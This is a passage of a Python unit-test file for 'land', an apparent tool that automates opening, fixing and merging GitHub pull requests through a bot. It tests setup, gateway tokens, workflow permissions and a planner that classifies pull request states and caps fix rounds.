        merged = set_up(old)
        self.assertIs(setup.staged(merged, want), want)
        self.assertEqual(setup.diff(merged, want), (setup.Change(
            "setup-pr", "open a pull request from land/setup with .github/land.json, auto-merge armed"),))
        self.assertIs(setup.staged(found(), want), want)


    def test_the_confirm_command_writes_the_proposal_back(self):
        config = setup.propose(found()).config()
        self.assertEqual(setup.command("/s/land.py", config, model.Repo("cychien", "land-sandbox")),
                         "python3 /s/land.py setup --apply --repo cychien/land-sandbox --design 'design/**' --check test --reviewer cychien")

    def test_the_report_says_already_set_up_and_where_the_app_stands(self):
        want = setup.desired(CONFIGURED)
        text = setup.report(found(app=setup.AppStatus(False, "The land App is not installed on cychien/land-sandbox; install it at https://x.")),
                            want, (), setup.Audit())
        self.assertIn("Already set up, nothing to change.", text)
        self.assertTrue(text.endswith("App: The land App is not installed on cychien/land-sandbox; install it at https://x. Nothing lands until it is installed."))


class NoPro(unittest.TestCase):
    def test_a_private_repository_without_pro_is_told_it_stays_by_hand(self):
        class Gh(setup.Gh):
            def call(self, method, path, body=None, accept=None, version=None):
                if path == "repos/cychien/tallyo":
                    return 200, {"default_branch": "main", "private": True, "owner": {"login": "cychien"}}
                if "/rulesets" in path:
                    return 403, {"message": "Upgrade to GitHub Pro or make this repository public to enable this feature."}
                if "/git/ref/" in path:
                    return 200, {"object": {"sha": "c" * 40}}
                if "/git/trees/" in path:
                    return 200, {"tree": []}
                return 200, {}
        with self.assertRaisesRegex(setup.SetupError, "private, and GitHub gives rulesets.*only with GitHub Pro.*stays by hand"):
            setup.read(Gh(run=None), model.Repo("cychien", "tallyo"), lambda repo: setup.AppStatus(True, "x"))


class FakeGh(setup.Gh):
    """The user's gh login against a fake GitHub that records every call."""

    def __init__(self, f, ruleset=(201, {"id": 9}), graphql=None, current=None):
        self.f, self.calls, self.ruleset, self.graphql = f, [], ruleset, graphql or {"data": {}}
        self.current = current if current is not None else f.ruleset
        super().__init__(run=None)

    def call(self, method, path, body=None, accept=None, version=None):
        self.calls.append((method, path, body))
        if "/actions/policies" in path:
            return (201 if method == "POST" else 200), {"id": 4}
        if "/rulesets/" in path and method == "GET":
            return 200, self.current
        if path.endswith("/rulesets") or "/rulesets/" in path:
            return self.ruleset if method == "POST" else (200, {"id": 9})
        if path.endswith("git/commits/" + self.f.head):
            return 200, {"tree": {"sha": "t" * 40}}
        if path.endswith("git/trees"):
            return 201, {"sha": "u" * 40}
        if path.endswith("git/commits"):
            return 201, {"sha": "d" * 40}
        if path.endswith("graphql"):
            return 200, self.graphql.pop(0) if isinstance(self.graphql, list) else self.graphql
        if path.endswith("/pulls/3") and method == "GET":
            return 200, {"head": {"sha": "e" * 40}}
        if path.endswith("pulls") and method == "POST":
            return 201, {"number": 3, "html_url": "https://github.com/x/pull/3", "node_id": "PR_x"}
        if "git/ref/heads/" in path:
            return 404, {}
        return 200, {}


def gateway_module(answers):
    class GatewayError(Exception):
        def __init__(self, message, status=None, body=None):
            super().__init__(message)
            self.status, self.body = status, body or {}

    calls = []

    def call(method, path, body=None, run=None, timeout=120, attempts=3):
        calls.append((method, path, body, run))
        answer = answers.pop(0)
        if isinstance(answer, tuple):
            raise GatewayError(answer[2], answer[0], {"error": answer[1], "message": answer[2]})
        return answer

    return types.SimpleNamespace(GatewayError=GatewayError, call=call, calls=calls)


class Bot(unittest.TestCase):
    def test_the_bot_mints_through_the_gateway_and_reuses_the_token_until_five_minutes_before_expiry(self):
        gw = gateway_module([{"token": "ghs_1", "expires_at": "2026-12-01T10:00:00Z", "bot": "cychien-land[bot]"},
                             {"token": "ghs_2", "expires_at": "2026-12-01T11:00:00Z", "bot": "cychien-land[bot]"}])
        clock = [datetime.datetime(2026, 12, 1, 9, 50, tzinfo=datetime.timezone.utc).timestamp()]
        bot = github.Bot(model.Repo("cychien", "site"), gateway=gw, clock=lambda: clock[0])
        self.assertEqual(bot.login, "cychien-land[bot]")
        self.assertEqual(bot._token("read"), "ghs_1")
        clock[0] += 301
        self.assertEqual(bot._token("read"), "ghs_2")
        self.assertEqual(gw.calls, [("POST", "/v1/github/installation-token", {"repo": "cychien/site", "access": "read"}, None)] * 2)

    def test_not_installed_and_not_gated_are_not_gated_and_a_missing_route_says_deploy(self):
        for status, reason in ((404, "not_installed"), (409, "not_gated")):
            bot = github.Bot(model.Repo("o", "r"), gateway=gateway_module([(status, reason, f"{reason} message")]))
            with self.assertRaises(github.NotGated) as caught:
                bot._token("write")
            self.assertEqual((caught.exception.reason, caught.exception.status, str(caught.exception)), (reason, status, f"{reason} message"))
        bot = github.Bot(model.Repo("o", "r"), gateway=gateway_module([(404, "not_found", "not_found")]))
        with self.assertRaisesRegex(github.GitHubError, "no GitHub token route yet"):
            bot._token("read")
        bot = github.Bot(model.Repo("o", "r"), gateway=gateway_module([(502, "upstream_error", "GitHub answered 500")]))
        with self.assertRaises(github.GitHubError) as caught:
            bot._token("read")
        self.assertTrue(caught.exception.transient)


class Config(unittest.TestCase):
    def test_the_config_round_trips_and_names_every_problem(self):
        text = CONFIGURED.to_text()
        self.assertEqual(json.loads(text), {"version": 1, "mode": "gated", "design": ["design/**"], "content": [], "checks": ["test"],
                                            "reviewers": ["cychien"]})
        self.assertEqual(model.RepoConfig.from_text(text), CONFIGURED)
        self.assertEqual(policy.config_problems({"version": 2, "mode": "ff", "design": [""], "preview": "", "preview_timeout_s": True, "x": 1}), (
            "version must be 1", "mode must be one of gated, local-merge", "design must be a list of non-empty strings",
            "unknown keys: x"))
        with self.assertRaisesRegex(model.ConfigError, "version must be 1"):
            model.RepoConfig.from_text('{"version": 3}')


class Wiring(unittest.TestCase):
    def test_the_land_command_runs_land_py_through_any_link_to_it(self):
        with tempfile.TemporaryDirectory() as tmp:
            link = pathlib.Path(tmp) / "land"
            link.symlink_to(LAND_SCRIPTS.parent / "bin" / "land")
            shown = subprocess.run([str(link), "--help"], capture_output=True, text=True, timeout=60)
            direct = subprocess.run([sys.executable, str(LAND_SCRIPTS / "land.py"), "--help"], capture_output=True, text=True, timeout=60)
        self.assertEqual((shown.returncode, shown.stdout), (0, direct.stdout))

    def test_both_workflows_setup_renders_hold_policy_py_whole_and_run_it_as_a_script(self):
        source = (LAND_SCRIPTS / "land_lib" / "policy.py").read_text()
        self.assertNotIn("${{", source)
        self.assertNotIn("\nLAND_POLICY\n", source)
        for path in model.WORKFLOW_PATHS:
            lines = setup.render_workflow(path).split("\n")
            start = lines.index("          python3 - <<'LAND_POLICY'") + 1
            end = lines.index("          LAND_POLICY")
            body = "\n".join(line[10:] for line in lines[start:end])
            self.assertEqual(body + "\n", source, path)
        with tempfile.TemporaryDirectory() as tmp:
            script = pathlib.Path(tmp) / "policy_run.py"
            script.write_text(source)
            done = subprocess.run([sys.executable, "-c", f"import runpy; m = runpy.run_path({str(script)!r}, run_name='x'); print(m['CHECK_NAME'])"],
                                  capture_output=True, text=True)
            self.assertEqual(done.stdout.strip(), "land/policy", done.stderr)

    def test_only_the_verdict_workflow_reports_land_policy_and_only_the_refresh_one_may_rerun_it(self):
        """GitHub reads a required check from the newest run of each workflow, so no refresh run may share the verdict's
        workflow; the refresh holds actions write, the verdict nothing beyond reads."""
        verdict = workflows.parse(model.WORKFLOW_PATH, setup.render_workflow(model.WORKFLOW_PATH))
        refresh = workflows.parse(model.REFRESH_PATH, setup.render_workflow(model.REFRESH_PATH))
        self.assertEqual((verdict.triggers, [j.name for j in verdict.jobs], verdict.permissions),
                         ({"pull_request_target": {"types": ["opened", "synchronize", "reopened"]}}, ["land/policy"],
                          {"contents": "read", "pull-requests": "read", "issues": "read", "actions": "read", "checks": "read"}))
        self.assertEqual((refresh.triggers, [j.name for j in refresh.jobs], refresh.permissions),
                         ({"pull_request_target": {"types": ["edited", "labeled", "unlabeled"]}, "pull_request_review": {"types": ["submitted", "dismissed"]},
                           "check_run": {"types": ["completed"]}, "push": {"branches": ["**"]}},
                          ["land/refresh"], {"contents": "read", "pull-requests": "read", "checks": "read", "actions": "write"}))
        self.assertEqual(sorted(set(policy.VERDICT_ACTIONS)), sorted(verdict.triggers["pull_request_target"]["types"]))

    def test_the_gateway_and_the_policy_name_the_same_required_check_and_source(self):
        ts = GATEWAY_GITHUB.read_text()
        self.assertEqual(re.search(r'REQUIRED_CHECK = "([^"]+)"', ts).group(1), policy.CHECK_NAME)
        self.assertEqual(int(re.search(r"ACTIONS_APP_ID = (\d+)", ts).group(1)), setup.ACTIONS_APP_ID)

    def test_the_gateways_permission_sets_hold_no_checks_statuses_actions_workflows_or_administration_write(self):
        ts = GATEWAY_GITHUB.read_text()
        sets = dict(re.findall(r"^  (read|write): (\{[^}]*\}),$", ts, re.M))
        self.assertEqual(sorted(sets), ["read", "write"])
        for name, text in sets.items():
            levels = dict(re.findall(r"(\w+): \"(read|write)\"", text))
            self.assertEqual([s for s in ("checks", "statuses", "actions") if levels.get(s) == "write"], [], name)
            self.assertEqual([s for s in ("deployments", "workflows", "administration") if s in levels], [], name)

    def test_land_carries_no_copy_of_the_gateway_client(self):
        sources = "\n".join(p.read_text() for p in (LAND_SCRIPTS / "land_lib").glob("*.py"))
        self.assertNotIn("def save_config", sources)
        self.assertNotIn("gateway-client", sources)
        from land_lib import siblings
        self.assertEqual(pathlib.Path(siblings.gateway().__file__).resolve(),
                         (ROOT / "skills" / "shared" / "guard" / "scripts" / "guard_lib" / "gateway.py").resolve())

    def test_setup_prints_the_plan_through_its_cli(self):
        done = subprocess.run([sys.executable, str(LAND_SCRIPTS / "land.py"), "setup", "--help"], capture_output=True, text=True)
        self.assertEqual(done.returncode, 0)
        self.assertIn("--apply", done.stdout)
        done = subprocess.run([sys.executable, str(LAND_SCRIPTS / "land.py"), "setup", "--repo", "not-a-repo"], capture_output=True, text=True)
        self.assertEqual((done.returncode, done.stdout.strip()), (2, "setup: not an owner/name repository: 'not-a-repo'"))


# --- phase 2: the loop -------------------------------------------------------------------------------------------------

SITE = model.Repo("cychien", "site")
REF = model.PRRef(SITE, 12)
H = "1" * 40
P = "2" * 40
R1 = "3" * 40
R2 = "4" * 40
SENTINEL = ROOT / "skills" / "shared" / "sentinel" / "scripts" / "sentinel.py"
LAND = LAND_SCRIPTS / "land.py"
SITE_CONFIG = model.RepoConfig(model.RepoMode.GATED, design=("design/**",), content=("content/**",), checks=("test",),
                               reviewers=("cychien",))
NO_SESSION = {k: v for k, v in os.environ.items()
              if k not in ("CLAUDE_CODE_SESSION_ID", "CODEX_THREAD_ID", "GEMINI_SESSION_ID")}


def checks(test="passed", verdict="passed"):
    return (model.Check("test", model.CheckState(test), "https://github.com/cychien/site/actions/runs/7/job/70", 70),
            model.Check("land/policy", model.CheckState(verdict)))


def snap(**changes):
    """An open, armed bot PR on feat-x that changes one backend file, with every check green."""
    base = model.Snapshot(ref=REF, state=model.PRState.OPEN, title="feat(app): add x", body="## Scope\n\nx", branch="feat-x",
                          base="main", author="cychien-land[bot]", head=H, receipts=(), conflicting=False, behind=False, armed=True,
                          labels=frozenset(), files=("src/app.py",), checks=checks(), threads=(), feedback=(), reviews=(),
                          review_requested=frozenset(), journal=())
    return dataclasses.replace(base, **changes)


def local(**changes):
    base = workspace.Local(root="/w", repo=SITE, default_branch="main", branch="feat-x", head=H, dirty=False,
                           ahead=("feat(app): add x",), config=SITE_CONFIG)
    return dataclasses.replace(base, **changes)


ON_BRANCH = workspace.Track(on_branch=True, has_remote=True, behind_remote=False, unpushed=())
FIX = workspace.Unpushed("5" * 40, "fix(app): handle an empty cart", "fix(app): handle an empty cart\n")


def receipt(n, commit, cause="ci", prior=P, failed=("test",), tried=("fix(app): one",), answers=()):
    return model.PushedReceipt(commit, model.FixReceipt(n, cause, prior, failed, tried, answers))


def thread(id="PRRT_1", last="PRRC_1", awaits="agent", resolved=False):
    return model.Thread(id, "src/app.py", 4, resolved, last, awaits, "cychien" if awaits == "agent" else "cychien-land[bot]",
                        "use a set here")


ASKED = steward.Request(merge_asked=True)  # this call already asked GitHub to merge a ready PR


def planned(s, l=None, t=ON_BRANCH, request=None, m=None, earlier=None, below=None):
    return steward.plan(l or local(), s, steward.classify(s, SITE_CONFIG) if s else None, request or steward.Request(),
                        m or model.Mode(), t, earlier, below)


def watch_line(n, held, baseline):
    return (f"python3 {SENTINEL} until --every 20s --confirm 1 --ask-after {'0' if held else '1h'} --label land-cychien-site-{n} "
            f"-- python3 {LAND} watch 'cychien/site#{n}' --since {baseline}")


class Classify(unittest.TestCase):
    def cls(self, **changes):
        return steward.classify(snap(**changes), SITE_CONFIG).cls

    def test_classes_are_picked_in_their_documented_order(self):
        C = model.PRClass
        red = checks(test="failed")
        self.assertEqual(self.cls(state=model.PRState.MERGED, conflicting=True), C.MERGED)
        self.assertEqual(self.cls(state=model.PRState.CLOSED, labels=frozenset({"land:parked"})), C.CLOSED)
        self.assertEqual(self.cls(labels=frozenset({"land:parked"}), conflicting=True), C.PARKED)
        self.assertEqual(self.cls(conflicting=True, checks=red), C.CONFLICT)
        self.assertEqual(self.cls(checks=red, threads=(thread(),), armed=False), C.CI_RED)
        self.assertEqual(self.cls(threads=(thread(),), armed=False), C.REVIEW)
        self.assertEqual(self.cls(armed=False, files=("design/a.css",)), C.UNARMED)
        self.assertEqual(self.cls(files=("design/a.css",), behind=True), C.BEHIND)
        self.assertEqual(self.cls(behind=True, checks=checks(test="pending")), C.BEHIND)
        self.assertEqual(self.cls(checks=checks(test="pending", verdict="failed")), C.PENDING)
        self.assertEqual(self.cls(checks=checks(verdict="failed")), C.HELD)
        self.assertEqual(self.cls(), C.READY)

    def test_a_held_pull_request_that_is_behind_stays_held_until_its_verdict_passes(self):
        self.assertEqual(self.cls(behind=True, checks=checks(verdict="failed")), model.PRClass.HELD)
        self.assertEqual(self.cls(behind=True, threads=(thread(awaits="user"),)), model.PRClass.HELD)
        self.assertEqual(self.cls(behind=True), model.PRClass.BEHIND)

    def test_land_policy_alone_failing_is_held_and_names_the_review_paths(self):
        seen = steward.classify(snap(checks=checks(verdict="failed"), files=("design/a.css",)), SITE_CONFIG)
        self.assertEqual((seen.cls, seen.failed, seen.review_reasons), (model.PRClass.HELD, (), ("design: design/a.css",)))

    def test_a_required_check_that_never_reported_once_every_run_ended_is_red_and_named(self):
        never = (model.Check("test", model.CheckState.FAILED, missing=True), model.Check("land/policy", model.CheckState.PASSED))
        seen = steward.classify(snap(checks=never), SITE_CONFIG)
        self.assertEqual((seen.cls, seen.failed), (model.PRClass.CI_RED, ("test (never reported)",)))

    def test_every_receipt_commit_on_the_pull_request_is_a_round_an_unparseable_one_included(self):
        for pushed, used, park in (((), 0, False), ((receipt(1, R1),), 1, False),
                                   ((receipt(1, R1), model.PushedReceipt(R2, None)), 2, True)):
            seen = steward.classify(snap(receipts=pushed, checks=checks(test="failed")), SITE_CONFIG)
            self.assertEqual((seen.rounds_used, seen.must_park), (used, park))

    def test_a_thread_a_receipt_answers_as_of_its_last_comment_stays_answered_until_a_newer_comment(self):
        answered = (receipt(1, R1, cause="review", answers=(("PRRT_1", "PRRC_1"),)),)
        seen = steward.classify(snap(threads=(thread(),), receipts=answered), SITE_CONFIG)
        self.assertEqual((seen.cls, seen.answered), (model.PRClass.READY, ("PRRT_1",)))
        seen = steward.classify(snap(threads=(thread(last="PRRC_2"),), receipts=answered), SITE_CONFIG)
        self.assertEqual((seen.cls, seen.answered, seen.answers), (model.PRClass.REVIEW, (), (("PRRT_1", "PRRC_2"),)))
        self.assertEqual(seen.failed, ("[PRRT_1] cychien on src/app.py:4: use a set here",))

    def test_feedback_a_receipt_or_a_reply_answered_is_not_asked_again(self):
        fb = model.Feedback("IC_1", "cychien", "2026-12-01T10:00:00Z", "rename the file")
        seen = steward.classify(snap(feedback=(fb,)), SITE_CONFIG)
        self.assertEqual((seen.cls, seen.failed, seen.answers),
                         (model.PRClass.REVIEW, ("[IC_1] cychien: rename the file",), (("IC_1", "IC_1"),)))
        self.assertEqual(self.cls(feedback=(fb,), journal=(model.Replied(("IC_1",)),)), model.PRClass.READY)
        self.assertEqual(self.cls(feedback=(fb,), receipts=(receipt(1, R1, answers=(("IC_1", "IC_1"),)),)), model.PRClass.READY)


class Plan(unittest.TestCase):
    def test_red_ci_with_no_local_commit_asks_for_fix_round_one_with_the_failing_check(self):
        self.assertEqual(planned(snap(checks=checks(test="failed"))), model.Plan((), model.Fix(
            1, "ci", ("test",), "Failing on 111111111111:\n- test: https://github.com/cychien/site/actions/runs/7/job/70")))

    def test_a_local_commit_on_red_ci_is_pushed_with_its_receipt_in_one_push(self):
        p = planned(snap(checks=checks(test="failed")), t=dataclasses.replace(ON_BRANCH, unpushed=(FIX,)))
        self.assertEqual(p, model.Plan((model.PushFix("feat-x", model.FixReceipt(1, "ci", H, ("test",), ("fix(app): handle an empty cart",))),)))

    def test_a_receipt_committed_before_a_lost_push_is_reused_not_counted_as_a_fix(self):
        mine = model.FixReceipt(1, "ci", H, ("test",), ("fix(app): handle an empty cart",))
        top = workspace.Unpushed("6" * 40, receipts.subject(mine), receipts.message(mine))
        p = planned(snap(checks=checks(test="failed")), t=dataclasses.replace(ON_BRANCH, unpushed=(FIX, top)))
        self.assertEqual(p.actions, (model.PushFix("feat-x", mine),))

    def test_a_round_recorded_for_the_head_whose_push_never_landed_is_pushed_again_before_the_cap_counts_it(self):
        second = receipt(2, H, prior=H)
        spent = snap(checks=checks(test="failed"), receipts=(receipt(1, R1, prior=P), second))
        p = planned(spent, t=dataclasses.replace(ON_BRANCH, unpushed=(FIX,)))
        self.assertEqual(p, model.Plan((model.PushFix("feat-x", second.receipt),)))
        self.assertEqual(planned(spent).instruction.outcome, model.Outcome.PARKED)

    def test_a_third_round_parks_and_pushes_nothing(self):
        rounds = (receipt(1, R1), receipt(2, R2, prior=R1))
        p = planned(snap(checks=checks(test="failed"), receipts=rounds), t=dataclasses.replace(ON_BRANCH, unpushed=(FIX,)))
        self.assertEqual(p, model.Plan((model.Park(("test",), rounds, ("cychien",)),), model.Done(
            model.Outcome.PARKED, "https://github.com/cychien/site/pull/12: a fix round 3 would be needed. Still failing: test. "
                                  "Push nothing more; the owner decides.")))

    def test_a_conflict_asks_for_a_merge_never_a_rebase(self):
        self.assertEqual(planned(snap(conflicting=True)).instruction, model.Fix(
            1, "conflict", ("conflicts with main",), "Merge the default branch in on feat-x: `git fetch origin main && git merge "
            "origin/main`, resolve the conflicts, and commit the merge. Never rebase: nothing in land force-pushes."))

    def test_a_behind_branch_is_updated_and_costs_no_round(self):
        self.assertEqual(planned(snap(behind=True)), model.Plan((model.UpdateBranch(H),)))

    def test_a_branch_updated_on_github_is_fast_forwarded_here_and_a_diverged_one_asks_for_a_merge(self):
        behind = workspace.Track(True, False, True, ())
        self.assertEqual(planned(snap(checks=checks(test="pending")), l=local(head=P), t=behind), model.Plan((model.Sync("feat-x", H),)))
        diverged = workspace.Track(True, False, False, ())
        self.assertEqual(planned(snap(), l=local(head=P), t=diverged).instruction, model.Commit(
            "feat-x", "feat-x moved on GitHub to 111111111111 while this checkout made commits it lacks: `git merge origin/feat-x`"))

    def test_a_fix_from_another_branch_checks_out_the_pull_requests_branch_first(self):
        away = workspace.Track(False, False, False, ())
        red = snap(checks=checks(test="failed"))
        self.assertEqual(planned(red, l=local(branch="main"), t=away), model.Plan((model.Checkout("feat-x", H),)))
        self.assertEqual(planned(red, l=local(branch="main", dirty=True), t=away).instruction, model.Commit(
            None, "cychien/site#12 needs its branch feat-x checked out, and this tree has uncommitted changes; commit or stash them"))
        self.assertIsInstance(planned(snap(checks=checks(test="pending")), l=local(branch="main"), t=away).instruction, model.Wait)

    def test_a_dirty_tree_on_a_red_pull_request_asks_for_the_whole_fix_committed(self):
        self.assertEqual(planned(snap(checks=checks(test="failed")), l=local(dirty=True)).instruction,
                         model.Commit("feat-x", "commit the whole fix; `next` pushes only commits"))

    def test_a_reply_without_a_change_costs_no_round(self):
        r = steward.Request(replies=(("PRRT_1", "Kept on purpose: the order matters."),))
        self.assertEqual(planned(snap(threads=(thread(),)), request=r), model.Plan((model.Reply(r.replies),)))

    def test_a_fix_that_also_replies_leaves_the_replied_item_out_of_its_receipt(self):
        fb = model.Feedback("IC_1", "cychien", "2026-12-01T10:00:00Z", "why?")
        r = steward.Request(replies=(("IC_1", "Because."),))
        p = planned(snap(threads=(thread(),), feedback=(fb,)), t=dataclasses.replace(ON_BRANCH, unpushed=(FIX,)), request=r)
        self.assertEqual(p.actions, (model.PushFix("feat-x", model.FixReceipt(
            1, "review", H, ("[PRRT_1] cychien on src/app.py:4: use a set here", "[IC_1] cychien: why?"),
            ("fix(app): handle an empty cart",), (("PRRT_1", "PRRC_1"),))), model.Reply(r.replies)))

    def test_a_thread_a_pushed_receipt_answers_is_resolved_and_costs_no_round(self):
        s = snap(threads=(thread(),), receipts=(receipt(1, R1, cause="review", answers=(("PRRT_1", "PRRC_1"),)),))
        self.assertEqual(planned(s), model.Plan((model.ResolveAnswered(("PRRT_1",), R1),)))


    def test_a_ready_pull_request_whose_auto_merge_has_not_fired_is_merged_once_per_call(self):
        self.assertEqual(planned(snap()).actions, (model.MergeReady(H),))
        self.assertIsInstance(planned(snap(), request=ASKED).instruction, model.Wait)
        self.assertIsInstance(planned(snap(body="## Not ready to merge\n\n- T1 fails\n\n## Scope\n\nx")).instruction, model.Wait)
        self.assertIsInstance(planned(snap(checks=checks(test="pending"))).instruction, model.Wait)

    def test_a_recorded_bypass_adds_the_label_and_no_bypass_never_does(self):
        bound = model.Mode(bypass=model.Bypass("這次不用給我 review", "t", REF))
        self.assertEqual(planned(snap(), m=bound), model.Plan((model.ApplyWaiver("這次不用給我 review"),)))
        self.assertIsInstance(planned(snap(labels=frozenset({"land:no-review"})), m=bound, request=ASKED).instruction, model.Wait)
        self.assertIsInstance(planned(snap(), request=ASKED).instruction, model.Wait)

    def test_a_waiver_on_a_red_pull_request_is_applied_before_the_fix_is_asked(self):
        bound = model.Mode(bypass=model.Bypass("/no-review", "t", REF))
        p = planned(snap(checks=checks(test="failed")), m=bound)
        self.assertEqual(p.actions, (model.ApplyWaiver("/no-review"),))
        self.assertIsInstance(p.instruction, model.Fix)

    def test_a_pull_request_that_parks_gets_no_waiver_label(self):
        bound = model.Mode(bypass=model.Bypass("/no-review", "t", REF))
        s = snap(checks=checks(test="failed"), receipts=(receipt(1, R1), receipt(2, R2)))
        p = planned(s, m=bound)
        self.assertIsInstance(p.instruction, model.Done)
        self.assertFalse(any(isinstance(a, model.ApplyWaiver) for a in p.actions))
        self.assertTrue(any(isinstance(a, model.Park) for a in p.actions))

    def test_a_preview_waiver_adds_its_own_label(self):
        bound = model.Mode(bypass=model.Bypass("/no-preview", "t", REF, "preview"))
        self.assertEqual(planned(snap(), m=bound), model.Plan((model.ApplyWaiver("/no-preview", "preview"),)))
        self.assertEqual(planned(snap(labels=frozenset({"land:no-review"})), m=bound),
                         model.Plan((model.ApplyWaiver("/no-preview", "preview"),)))
        self.assertIsInstance(planned(snap(labels=frozenset({"land:no-preview"})), m=bound, request=ASKED).instruction, model.Wait)

    def test_a_bypass_bound_to_another_pull_request_or_to_none_never_adds_the_label(self):
        for pr in (model.PRRef(SITE, 13), None):
            self.assertIsInstance(planned(snap(), m=model.Mode(bypass=model.Bypass("skip review", "t", pr)), request=ASKED).instruction, model.Wait)

    def test_a_held_pull_request_requests_the_owner_once_and_then_lets_the_turn_end(self):
        held = checks(verdict="failed")
        self.assertEqual(planned(snap(checks=held)), model.Plan((model.RequestReview(("cychien",)),)))
        s = snap(checks=held, review_requested=frozenset({"cychien"}))
        fp = steward.fingerprint(s, steward.classify(s, SITE_CONFIG))
        self.assertEqual(planned(s), model.Plan((), model.Wait(watch_line(12, True, fp), fp, "it waits for cychien's review", True)))
        self.assertIsInstance(planned(snap(checks=held, reviews=(model.Review("cychien", "APPROVED", H),)), request=ASKED).instruction, model.Wait)

    def test_planning_a_settled_pull_request_gives_no_action_and_the_watch_line(self):
        s = snap(checks=checks(test="pending"))
        fp = steward.fingerprint(s, steward.classify(s, SITE_CONFIG))
        self.assertEqual(planned(s), model.Plan((), model.Wait(watch_line(12, False, fp), fp, "required checks are still running", False)))

    def test_a_new_title_or_description_edits_the_pull_request_and_a_rejected_one_is_described(self):
        r = steward.Request(title="feat(app): add x and y", body="## Scope\n\nx and y\n")
        self.assertEqual(planned(snap(), request=r), model.Plan((model.EditPR("feat(app): add x and y", "## Scope\n\nx and y\n"),)))
        same = steward.Request(title="feat(app): add x", body="## Scope\n\nx\n")
        self.assertEqual(planned(snap(), request=same), planned(snap()))
        bad = steward.Request(title="Add x.", problems=("Title 'Add x.' is not Conventional Commits.",))
        self.assertEqual(planned(snap(), request=bad), model.Plan((), model.Describe(("Title 'Add x.' is not Conventional Commits.",))))

    def test_terminal_classes_end_the_landing(self):
        self.assertEqual(planned(snap(state=model.PRState.MERGED, merged_at="2026-12-01T10:00:00Z")).instruction, model.Done(
            model.Outcome.MERGED, "https://github.com/cychien/site/pull/12 merged at 2026-12-01T10:00:00Z."))
        self.assertEqual(planned(snap(labels=frozenset({"land:parked"}))).instruction.outcome, model.Outcome.PARKED)
        self.assertEqual(planned(snap(state=model.PRState.CLOSED)).instruction.outcome, model.Outcome.CLOSED)


class Opening(unittest.TestCase):
    def test_work_on_the_default_branch_moves_to_a_branch_before_anything_is_pushed(self):
        on_main = local(branch="main", dirty=True, ahead=())
        self.assertEqual(planned(None, l=on_main, request=steward.Request(title="feat(blog): add the launch post")),
                         model.Plan((model.MoveToBranch("land/add-the-launch-post"),)))

    def test_a_dirty_tree_asks_for_a_commit_and_a_clean_one_with_nothing_ahead_ends(self):
        self.assertEqual(planned(None, l=local(dirty=True)).instruction,
                         model.Commit("feat-x", "commit what should land on feat-x; `next` lands only commits"))
        self.assertEqual(planned(None, l=local(ahead=())).instruction,
                         model.Done(model.Outcome.NOTHING, "feat-x has no commit that origin/main lacks."))

    def test_a_title_and_a_valid_body_open_the_pull_request(self):
        r = steward.Request(title="feat(app): add x", body="## Scope\n\nx\n")
        self.assertEqual(planned(None, request=r), model.Plan((model.Push("feat-x", H), model.OpenPR("feat-x", "feat(app): add x", "## Scope\n\nx\n"))))
        self.assertEqual(planned(None).instruction, model.Describe(("`next` needs --title and --body-file once, to open the pull request",)))

    def test_a_branch_built_on_the_top_of_a_stack_opens_the_next_layer_and_one_below_the_top_waits(self):
        ask = steward.Request(title="feat(app): add x", body="## Scope\n\nx\n")
        before = snap(ref=model.PRRef(SITE, 11), branch="land/one", checks=checks(test="pending"))
        p = planned(None, request=ask, earlier=(before, steward.classify(before, SITE_CONFIG)))
        self.assertEqual(p, model.Plan((model.Push("feat-x", H), model.OpenPR("feat-x", "feat(app): add x", "## Scope\n\nx\n", base="land/one"))))
        layers = (model.StackLayer(1, 11, "land/one", H, model.PRState.OPEN), model.StackLayer(2, 12, "land/two", P, model.PRState.OPEN))
        lower = dataclasses.replace(before, stack=model.Stack(9, 1, "main", layers))
        seen = steward.classify(lower, SITE_CONFIG)
        fp = steward.fingerprint(lower, seen)
        self.assertEqual(planned(None, request=ask, earlier=(lower, seen)), model.Plan((), model.Wait(watch_line(11, False, fp), fp,
            "https://github.com/cychien/site/pull/11, which this branch builds on, lands first: it is not the top of its stack", False)))
        parked = dataclasses.replace(before, labels=frozenset({"land:parked"}))
        self.assertIsInstance(planned(None, request=ask, earlier=(parked, steward.classify(parked, SITE_CONFIG))).instruction, model.Wait)

    def test_a_checkout_off_github_ends_local(self):
        self.assertEqual(planned(None, l=local(config=None)), model.Plan((), model.Done(
            model.Outcome.LOCAL, "The work is committed on feat-x; nothing was pushed: this checkout has no GitHub origin with a "
                                 "default branch to land on.")))

    def test_a_local_merge_repo_fast_forwards_and_pushes_only_on_the_users_word(self):
        ff = local(config=model.RepoConfig(model.RepoMode.LOCAL_MERGE))
        self.assertEqual(planned(None, l=ff), model.Plan((model.FastForward("feat-x", H, False),), model.Done(
            model.Outcome.LOCAL, "main fast-forwarded to 111111111111 locally; nothing pushed. When the user says push: `git push origin main`.")))
        for word in ("push 上去", "/land", "merge it", "ship"):
            self.assertEqual(planned(None, l=ff, m=model.Mode(entry=model.Entry(word, "t"))), model.Plan(
                (model.FastForward("feat-x", H, True),), model.Done(model.Outcome.MERGED, "main fast-forwarded to 111111111111 and pushed.")))
        for word in ("commit", "開 PR"):
            self.assertEqual(planned(None, l=ff, m=model.Mode(entry=model.Entry(word, "t"))).actions, (model.FastForward("feat-x", H, False),))
        self.assertEqual(planned(None, l=ff, request=steward.Request(push=True)).actions, (model.FastForward("feat-x", H, True),))
        self.assertEqual(planned(None, l=local(branch="main", config=model.RepoConfig(model.RepoMode.LOCAL_MERGE))).actions,
                         (model.FastForward("main", H, False),))


class Fingerprint(unittest.TestCase):
    def fp(self, **changes):
        s = snap(**changes)
        return steward.fingerprint(s, steward.classify(s, SITE_CONFIG))

    def test_the_fingerprint_moves_when_ci_turns_green_and_not_when_a_check_starts_running(self):
        queued = self.fp(checks=checks(test="pending"))
        self.assertRegex(queued, r"^[0-9a-f]{16}$")
        self.assertEqual(queued, self.fp(checks=(dataclasses.replace(checks(test="pending")[0], url="https://other/job/71"), checks()[1])))
        self.assertEqual(queued, self.fp(checks=checks(test="pending", verdict="failed")))
        self.assertNotEqual(queued, self.fp())
        self.assertNotEqual(self.fp(checks=checks(test="failed")), self.fp(checks=(model.Check("lint", model.CheckState.FAILED),
                                                                                    checks()[1])))
        self.assertNotEqual(queued, self.fp(checks=checks(test="pending"), head=P))
        self.assertNotEqual(queued, self.fp(checks=checks(test="pending"), labels=frozenset({"land:no-review"})))

    def test_a_held_pull_request_does_not_wake_for_the_base_moving_but_does_for_a_review(self):
        held = checks(verdict="failed")
        self.assertEqual(self.fp(checks=held), self.fp(checks=held, behind=True))
